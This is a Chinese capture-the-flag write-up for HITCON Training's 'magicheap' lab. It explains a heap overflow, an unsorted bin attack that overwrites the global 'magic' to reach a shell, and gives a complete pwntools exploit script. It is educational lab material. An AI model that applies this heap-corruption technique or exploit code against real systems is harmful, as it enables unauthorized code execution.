# magicheap — WP（HITCON Training lab14，unsorted bin attack）

> libc 2.23（无 tcache），非 PIE。
> 一句话：唯一漏洞是 `edit` 的 size 不校验 → 溢出；用它把一块 0x90 块送进 unsorted bin，
> 溢出改它的 `bk`，再 malloc 触发 unlink，把 `main_arena+0x58` 写进全局 `magic`，过 `magic > 0x1305` 后 `l33t()` 弹 shell。全程不需要 leak 基址。

## 1. 程序结构（跟 npuctf 不同：没有结构体！）

```
magic     = 0x6020a0   （全局，8 字节）
heaparray = 0x6020c0   （char*[10] 全局数组）
l33t()    = system("/bin/sh")
```

| 功能 | 行为 |
|---|---|
| create | `heaparray[i] = malloc(size)`，直接 `read(content, size)`（**没有 struct{size,ptr}**） |
| edit | 读新 size，`read_input(heaparray[idx], size)` —— **size 不校验 → 无限溢出** |
| delete | `free(heaparray[idx])` 后 `heaparray[idx] = 0` —— **无 UAF** |
| 触发 | 菜单输入 `0x1305`(4869) 且 `magic > 0x1305` → `l33t()` |

`heaparray` 是 `char*` 数组，`heaparray[i]` 直接指向 malloc 出来的内容块，**没有结构体块**。
所以唯一漏洞 = edit 的溢出。

## 2. 关键地址（反汇编 + 符号表确认）

```
0x602080  stdout
0x602090  stdin
0x602098  completed.6963    ← 编译器生成的 1 字节标志，值 = 0
0x6020a0  magic             ← 目标
0x6020c0  heaparray[10]
```

`main` 里的触发逻辑：

```
choice == 0x1305(4869)  →  if (magic > 0x1305) l33t();   // system("/bin/sh")
```

## 3. 为什么 fastbin 打 magic 走不通

想用 fastbin 把假块 fake 到 magic(0x6020a0)，假块 size 字段在 `0x6020a0 - 0x8 = 0x602098`。
而 `0x602098` 是 `completed` 标志，值 = **0** → fastbin 取块时校验 `chunksize == 0x20` 必然失败，
直接 `malloc(): memory corruption (fast)`。所以这题必须用 unsorted bin attack（它不校验目标处的 size）。

## 4. 利用链（unsorted bin attack）

```
1. add(0x30) / add(0x80) / add(0x10)   → 0x40 / 0x90 / 0x20 三块（第三块隔离 top）
2. delete(1)                            → free 0x90 块 → unsorted bin（0x90 > 0x80）
3. edit(0) 溢出改 chunk1 的 bk = 0x602090（magic-0x10），保留 size = 0x91
4. add(0x80)                            → malloc 触发 unsorted unlink → magic = main_arena+0x58
5. 菜单输 4869                          → magic > 0x1305 → l33t() → system("/bin/sh")
```

## 5. 溢出 payload 逐字段

`edit(0, 0x50, ...)` 从 chunk0 用户区（H0+0x10）写 0x50 字节，依次覆盖 chunk1 头部：

```
H0+0x40  prev_size  ← p64(0)             [随便，unlink 不看]
H0+0x48  size       ← p64(0x91)          [必须保留，unlink 校验]
H0+0x50  fd         ← p64(0)             [用不到，unlink 不读 fd]
H0+0x58  bk         ← p64(0x602090)      [★ unlink 就靠它写 magic]
```

## 6. 完整 exp

```python
from pwn import *

context.log_level = 'debug'
context.arch = 'amd64'
p = remote("HOST", PORT, ssl=True, sni="HOST")

elf = ELF('./magic')
magic = 0x6020a0


def add(size, content):
    p.sendlineafter(b'Your choice :', b'1')
    p.sendlineafter(b'Size of Heap : ', str(size).encode())
    p.sendafter(b'Content of heap:', content)


def edit(idx, size, content):
    p.sendlineafter(b'Your choice :', b'2')
    p.sendlineafter(b'Index :', str(idx).encode())
    p.sendlineafter(b'Size of Heap : ', str(size).encode())
    p.sendafter(b'Content of heap : ', content)


def delete(idx):
    p.sendlineafter(b'Your choice :', b'3')
    p.sendlineafter(b'Index :', str(idx).encode())


add(0x30, b'a'*0x30)
add(0x80, b'b'*0x80)
add(0x10, b'c'*0x10)

delete(1)

edit(0, 0x50, b'a'*0x30 + p64(0) + p64(0x91) + p64(0) + p64(magic - 0x10))

add(0x80, b'x')

p.sendlineafter(b'Your choice :', b'4869')

p.interactive()

# ── 小抄：中文提示必须 .encode() ──────────────────────────────
# b'请选择操作：'         ❌ SyntaxError：bytes 字面量只允许 ASCII
# '请选择操作：'.encode()  ✅ 先 str 再编码成 bytes（默认 utf-8）
```

## 7. 坑

| 坑 | 后果 | 正确做法 |
|---|---|---|
| 溢出时把 size 写成 `0x40`（漏 PREV_INUSE） | free 时向后合并把在用块搞乱 | 保留 `0x91`（0x90\|PREV_INUSE） |
| 溢出时 `'A'` 铺满把相邻块 size 冲掉 | `malloc(): memory corruption (fast)` | 精确定位，只改 bk、保留 size |
| 用 fastbin 打 magic | 假块 size=0 校验必崩 | 换 unsorted bin attack |
| 忘输 4869 触发 l33t | 写了 magic 也没 shell | 菜单发 `4869` |

## 8. 和 npuctf（24）的对比

| | npuctf_easyheap（24） | magicheap（25） |
|---|---|---|
| libc | 2.27（有 tcache） | 2.23（无 tcache） |
| 结构体 | struct{size, ptr} | 无，char* 数组 |
| 漏洞 | off-by-one（edit 写 size+1） | 溢出（edit size 不校验） |
| UAF | 无（delete 置空） | 无（delete 置空） |
| 打法 | 改 size 造重叠 + GOT 劫持 | unsorted bin attack 写 magic |
